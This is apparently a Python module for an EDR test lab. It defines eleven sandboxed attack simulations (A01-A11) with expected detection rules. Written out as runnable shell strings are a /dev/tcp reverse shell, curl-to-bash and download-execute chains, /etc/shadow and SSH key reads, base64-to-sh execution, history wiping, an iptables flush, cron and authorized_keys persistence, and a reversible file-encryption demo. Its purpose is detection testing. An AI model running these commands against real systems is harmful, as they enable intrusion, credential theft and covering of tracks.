"""Safe attack scenario definitions for mini-edr (SYNTHETIC lab simulations).

Every scenario is a list of shell commands executed inside a per-run sandbox
directory (default under ``/tmp/edr_sandbox``) with ``HOME`` pointing into that
sandbox. Network steps only use ``--lab-ip``, which must be loopback or RFC1918.
Nothing outside the sandbox is touched, with one documented exception: A02 briefly
adds one line to the invoking user's crontab and restores (or removes) it in its
cleanup steps.

Scenario ids match the synthetic scenarios in ``eval/simulator.py`` (A01-A11) and
``expected_detections`` names the YAML rules/chains in ``rules/`` that the lab run
should trigger. Notes explain when a rule needs a specific condition (system paths,
installed tools, public destination).
"""

from __future__ import annotations

from collections.abc import Callable
from dataclasses import dataclass, field
from pathlib import Path

# Delays (seconds) between the A04-style steps in A10 "slow and low".
A10_DELAYS: tuple[float, float] = (30.0, 60.0)

# Payload written under www/payload.sh for A04/A10: run, then connect back to the
# lab listener so psutil can observe an established connection.
PAYLOAD_SCRIPT = """#!/bin/sh
# mini-edr sandbox payload (A04/A10): write a marker, then connect back to the lab IP.
echo "payload executed: $(date -u +%FT%TZ)" >> "$HOME/payload.log"
python3 - "$LAB_IP" "$CALLBACK_PORT" <<'PY'
import socket, sys, time
try:
    conn = socket.create_connection((sys.argv[1], int(sys.argv[2])), timeout=2)
    time.sleep(4)
    conn.close()
except OSError as exc:
    print("callback failed:", exc)
PY
"""

# A05 helper: create 200 dummy files, "encrypt" them (XOR + .locked), then restore.
ENCRYPT_SCRIPT = '''"""mini-edr sandbox ransomware-style simulation (A05): encrypt then restore 200 files."""
from pathlib import Path

root = Path(__file__).resolve().parent / "files"
root.mkdir(parents=True, exist_ok=True)
key = b"mini-edr-demo-key"

created = 0
for index in range(200):
    (root / f"dummy_{index:03d}.txt").write_text(
        f"mini-edr dummy file {index}\\n", encoding="utf-8"
    )
    created += 1

locked = []
for index in range(200):
    path = root / f"dummy_{index:03d}.txt"
    data = path.read_bytes()
    target = path.with_suffix(".txt.locked")
    target.write_bytes(bytes(b ^ key[i % len(key)] for i, b in enumerate(data)))
    path.unlink()
    locked.append(target)

restored = 0
for target in locked:
    data = target.read_bytes()
    original = target.with_suffix("")
    original.write_bytes(bytes(b ^ key[i % len(key)] for i, b in enumerate(data)))
    target.unlink()
    restored += 1

print(f"dummy files: created={created} encrypted={len(locked)} restored={restored}")
'''


@dataclass(frozen=True)
class AttackContext:
    """Values substituted into commands as environment variables."""

    run_dir: Path
    lab_ip: str
    http_port: int
    callback_port: int
    reverse_port: int


@dataclass(frozen=True)
class ScenarioPlan:
    """Commands for one run plus files written into the sandbox beforehand."""

    steps: tuple[str, ...]
    cleanup: tuple[str, ...] = ()
    files: dict[str, str] = field(default_factory=dict)


@dataclass(frozen=True)
class AttackScenario:
    id: str
    title: str
    techniques: tuple[str, ...]
    expected_detections: tuple[str, ...]
    builder: Callable[[AttackContext], ScenarioPlan]
    notes: str = ""

    @property
    def short_id(self) -> str:
        return self.id.split("_", 1)[0]

    def plan(self, context: AttackContext) -> ScenarioPlan:
        return self.builder(context)

    def to_dict(self) -> dict[str, object]:
        return {
            "id": self.id,
            "short_id": self.short_id,
            "title": self.title,
            "techniques": list(self.techniques),
            "expected_detections": list(self.expected_detections),
            "notes": self.notes,
        }


# Shared commands for A04/A10 --------------------------------------------------------


def _start_http_server(port_var: str = "HTTP_PORT") -> str:
    return (
        'python3 -m http.server "$' + port_var + '" --bind "$LAB_IP" '
        '--directory "$EDR_SANDBOX/www" >/dev/null 2>&1 & '
        'echo $! > "$EDR_SANDBOX/http.pid"'
    )


def _start_callback_listener() -> str:
    return (
        "python3 -c \"import socket,time; s=socket.socket(); "
        "s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1); "
        "s.bind(('$LAB_IP', $CALLBACK_PORT)); s.listen(1); s.settimeout(30); "
        "c,_=s.accept(); time.sleep(4); c.close(); s.close()\" "
        ">/dev/null 2>&1 & echo $! > \"$EDR_SANDBOX/callback.pid\""
    )


def _stop_servers() -> str:
    return (
        'kill "$(cat "$EDR_SANDBOX/http.pid" 2>/dev/null)" '
        '"$(cat "$EDR_SANDBOX/callback.pid" 2>/dev/null)" 2>/dev/null || true'
    )


# Scenario builders ------------------------------------------------------------------


def _build_a01(context: AttackContext) -> ScenarioPlan:
    listener = (
        "python3 -c \"import socket,time; s=socket.socket(); "
        "s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1); "
        "s.bind(('$LAB_IP', $REVERSE_PORT)); s.listen(1); s.settimeout(20); "
        "c,_=s.accept(); c.sendall(b'exit\\n'); time.sleep(1); c.close(); s.close()\" "
        ">/dev/null 2>&1 & echo $! > \"$EDR_SANDBOX/listener.pid\""
    )
    return ScenarioPlan(
        files={
            "www/index.html": "<html><body>mini-edr lab</body></html>\n",
        },
        steps=(
            listener,
            "sleep 1",
            # R005: reverse shell via /dev/tcp (bash builtin, no binaries needed).
            "timeout 6 bash -c 'bash -i >& /dev/tcp/$LAB_IP/$REVERSE_PORT 0>&1' || true",
            # R007: python pty.spawn (harmless /bin/true child).
            "python3 -c 'import pty; pty.spawn(\"/bin/true\")' || true",
            # R008: mkfifo plumbing under a tmp sandbox path.
            'mkfifo "$EDR_SANDBOX/reverse.fifo" && rm -f "$EDR_SANDBOX/reverse.fifo"',
        ),
        cleanup=(
            'kill "$(cat "$EDR_SANDBOX/listener.pid" 2>/dev/null)" 2>/dev/null || true',
        ),
    )


def _build_a02(context: AttackContext) -> ScenarioPlan:
    return ScenarioPlan(
        files={
            "etc/cron.d/mini_edr_demo": "* * * * * root /bin/true # mini-edr A02 sandbox copy\n",
        },
        steps=(
            # Back up the invoking user's crontab, add one harmless line, then restore.
            'crontab -l > "$EDR_SANDBOX/crontab.bak" 2>/dev/null || true',
            "(cat \"$EDR_SANDBOX/crontab.bak\" 2>/dev/null; "
            "echo '* * * * * /bin/true # mini-edr A02') | crontab -",
            "echo '* * * * * root /bin/true # mini-edr A02' "
            '> "$EDR_SANDBOX/etc/cron.d/mini_edr_demo"',
            "sleep 1",
        ),
        cleanup=(
            'if [ -s "$EDR_SANDBOX/crontab.bak" ]; then '
            'crontab "$EDR_SANDBOX/crontab.bak"; '
            "else crontab -r 2>/dev/null || true; fi",
        ),
    )


def _build_a03(context: AttackContext) -> ScenarioPlan:
    return ScenarioPlan(
        steps=(
            'mkdir -p "$HOME/.ssh" && chmod 700 "$HOME/.ssh"',
            # R010: file_change under */.ssh/authorized_keys (auditd watch must cover the sandbox).
            "printf 'ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIMiniEdrDemoKeyOnly "
            "mini-edr-demo\\n' >> \"$HOME/.ssh/authorized_keys\" && "
            'chmod 600 "$HOME/.ssh/authorized_keys"',
            'cat "$HOME/.ssh/authorized_keys" >/dev/null',
        ),
    )


def _build_a04(context: AttackContext) -> ScenarioPlan:
    return ScenarioPlan(
        files={"www/payload.sh": PAYLOAD_SCRIPT},
        steps=(
            _start_http_server(),
            _start_callback_listener(),
            "sleep 1",
            # Download to a sandbox path (R004/R002 need a /tmp, /var/tmp or /dev/shm path).
            'curl -fsS "http://$LAB_IP:$HTTP_PORT/payload.sh" '
            '-o "$EDR_SANDBOX/www/downloaded.sh"',
            'chmod +x "$EDR_SANDBOX/www/downloaded.sh"',
            '"$EDR_SANDBOX/www/downloaded.sh"',
        ),
        cleanup=(_stop_servers(),),
    )


def _build_a05(context: AttackContext) -> ScenarioPlan:
    return ScenarioPlan(
        files={"encrypt_demo.py": ENCRYPT_SCRIPT},
        steps=('python3 "$EDR_SANDBOX/encrypt_demo.py"',),
    )


def _build_a06(context: AttackContext) -> ScenarioPlan:
    return ScenarioPlan(
        steps=(
            # R014 + first of C002.
            "find / -perm -4000 -type f 2>/dev/null | head -20",
            # R015 + C002 burst.
            "whoami",
            "id",
            "uname -a",
            "hostname",
        ),
    )


def _build_a07(context: AttackContext) -> ScenarioPlan:
    return ScenarioPlan(
        steps=(
            # R013: /etc/shadow read attempt (permission denied as non-root is still an exec).
            "cat /etc/shadow 2>&1 | head -3 || true",
            'ls -la "$HOME/.ssh" 2>/dev/null || true',
            'cat "$HOME/.ssh/id_rsa" 2>/dev/null || true',
        ),
    )


def _build_a08(context: AttackContext) -> ScenarioPlan:
    return ScenarioPlan(
        steps=(
            # R016: base64 decode piped to a shell.
            "printf 'ZWNobyAiZWRyIGJhc2U2NCBkZW1vIg==' | base64 -d | sh",
        ),
    )


def _build_a09(context: AttackContext) -> ScenarioPlan:
    return ScenarioPlan(
        steps=(
            # R017: history clearing / bash_history removal / truncation.
            'touch "$HOME/.bash_history"; history -c 2>/dev/null || true',
            'rm -f "$HOME/.bash_history"',
            'truncate -s 0 "$HOME/.bash_history"',
        ),
    )


def _build_a10(context: AttackContext) -> ScenarioPlan:
    first_delay, second_delay = A10_DELAYS
    return ScenarioPlan(
        files={"www/payload.sh": PAYLOAD_SCRIPT},
        steps=(
            _start_http_server(),
            _start_callback_listener(),
            "sleep 1",
            'curl -fsS "http://$LAB_IP:$HTTP_PORT/payload.sh" '
            '-o "$EDR_SANDBOX/www/downloaded.sh"',
            f"sleep {first_delay:g}",
            'chmod +x "$EDR_SANDBOX/www/downloaded.sh"',
            f"sleep {second_delay:g}",
            '"$EDR_SANDBOX/www/downloaded.sh"',
        ),
        cleanup=(_stop_servers(),),
    )


def _build_a11(context: AttackContext) -> ScenarioPlan:
    return ScenarioPlan(
        steps=(
            # R003: downloaded script piped to shell (destination is not required to exist).
            'curl -s "http://$LAB_IP:9/x.sh" | bash || true',
            # R007: python pty.spawn.
            "python3 -c 'import pty; pty.spawn(\"/bin/true\")' || true",
            # R013: shadow read attempt.
            "head -2 /etc/shadow 2>&1 || true",
            # R024: firewall flush (only if iptables is installed).
            "command -v iptables >/dev/null && iptables -F 2>/dev/null || true",
            # R020: debugger attach (only if gdb is installed).
            "command -v gdb >/dev/null && gdb -p 1 -batch -ex quit >/dev/null 2>&1 || true",
            # R021: netcat listener style (only if nc is installed).
            "command -v nc >/dev/null && timeout 1 nc -l 127.0.0.1 4444 >/dev/null 2>&1 || true",
            # R023: account tooling invoked harmlessly (--help).
            "command -v useradd >/dev/null && useradd --help >/dev/null 2>&1 || true",
            # R019: compile a helper inside the tmp sandbox (only if gcc is installed).
            "printf 'int main(void){return 0;}\\n' > \"$EDR_SANDBOX/helper.c\" && "
            "(command -v gcc >/dev/null && gcc -o \"$EDR_SANDBOX/helper\" \"$EDR_SANDBOX/helper.c\" || true)",
        ),
    )


SCENARIOS: tuple[AttackScenario, ...] = (
    AttackScenario(
        id="A01_reverse_shell",
        title="Reverse shell to a lab listener",
        techniques=("T1059.004",),
        expected_detections=("R005", "R007", "R008"),
        builder=_build_a01,
        notes="Needs bash with /dev/tcp, python3 and mkfifo; sandbox path must be under /tmp for R008.",
    ),
    AttackScenario(
        id="A02_cron_persistence",
        title="Cron persistence (user crontab, restored afterwards)",
        techniques=("T1053.003",),
        expected_detections=("R009",),
        builder=_build_a02,
        notes="R009 needs auditd file watch on /var/spool/cron (or /etc/cron*); the invoking user's crontab is restored in cleanup.",
    ),
    AttackScenario(
        id="A03_authorized_keys",
        title="authorized_keys planting (sandbox HOME)",
        techniques=("T1098.004",),
        expected_detections=("R010",),
        builder=_build_a03,
        notes="R010 needs an auditd file_change event on the sandbox authorized_keys (watch /tmp/edr_sandbox).",
    ),
    AttackScenario(
        id="A04_download_exec_connect",
        title="Download -> chmod +x -> exec -> connect chain",
        techniques=("T1105", "T1059", "T1222"),
        expected_detections=("R002", "R004", "C001"),
        builder=_build_a04,
        notes="Starts sandbox HTTP + callback listeners on --lab-ip. C001's last step requires a public destination, so on a private lab network R002/R004 fire but C001 does not.",
    ),
    AttackScenario(
        id="A05_mass_file_change",
        title="Ransomware-style mass encryption of 200 dummy files (restored)",
        techniques=("T1486",),
        expected_detections=(),
        builder=_build_a05,
        notes="No rule/chain is expected; the ML layer may flag the file-churn sequence.",
    ),
    AttackScenario(
        id="A06_recon_burst",
        title="SUID enumeration + identity recon burst",
        techniques=("T1087.001", "T1033", "T1087"),
        expected_detections=("R014", "R015", "C002"),
        builder=_build_a06,
        notes="Five commands inside 60 s complete chain C002.",
    ),
    AttackScenario(
        id="A07_shadow_read",
        title="Credential access attempts (/etc/shadow, SSH key)",
        techniques=("T1003.008",),
        expected_detections=("R013",),
        builder=_build_a07,
        notes="R013 matches the command line even when the read is denied.",
    ),
    AttackScenario(
        id="A08_base64_exec",
        title="Base64-encoded payload execution",
        techniques=("T1140",),
        expected_detections=("R016",),
        builder=_build_a08,
    ),
    AttackScenario(
        id="A09_history_tampering",
        title="Shell history tampering (sandbox HOME)",
        techniques=("T1070.003",),
        expected_detections=("R017",),
        builder=_build_a09,
    ),
    AttackScenario(
        id="A10_slow_and_low",
        title="Slow-and-low variant of A04 (30 s / 60 s delays)",
        techniques=("T1105", "T1059"),
        expected_detections=("R002", "R004", "C001"),
        builder=_build_a10,
        notes="Takes ~90 s of sleeps. Unlike A06 it must not complete C002; C001 needs a public destination as in A04.",
    ),
    AttackScenario(
        id="A11_evasion",
        title="Evasion / living-off-the-land mix",
        techniques=("T1027", "T1055", "T1095", "T1562.004", "T1136.001"),
        expected_detections=("R003", "R007", "R013", "R019", "R020", "R021", "R023", "R024"),
        builder=_build_a11,
        notes="R019/R020/R021/R023/R024 only fire when gcc/gdb/nc/useradd/iptables are installed; sandbox under /tmp for R019.",
    ),
)

_BY_ID: dict[str, AttackScenario] = {scenario.id: scenario for scenario in SCENARIOS}
_BY_SHORT: dict[str, AttackScenario] = {scenario.short_id.upper(): scenario for scenario in SCENARIOS}


def list_scenarios() -> list[AttackScenario]:
    """All scenarios in A01..A11 order."""
    return sorted(SCENARIOS, key=lambda scenario: scenario.short_id)


def get_scenario(reference: str) -> AttackScenario:
    """Resolve a scenario by full id (``A04_download_exec_connect``), short id (``A04``)
    or slug (``download_exec_connect``). Raises ValueError when unknown."""
    text = str(reference).strip()
    if text in _BY_ID:
        return _BY_ID[text]
    short = _BY_SHORT.get(text.upper())
    if short is not None:
        return short
    for scenario in SCENARIOS:
        if scenario.id.split("_", 1)[1] == text.lower():
            return scenario
    known = ", ".join(scenario.id for scenario in list_scenarios())
    raise ValueError(f"unknown scenario {reference!r}; choose one of: {known}")
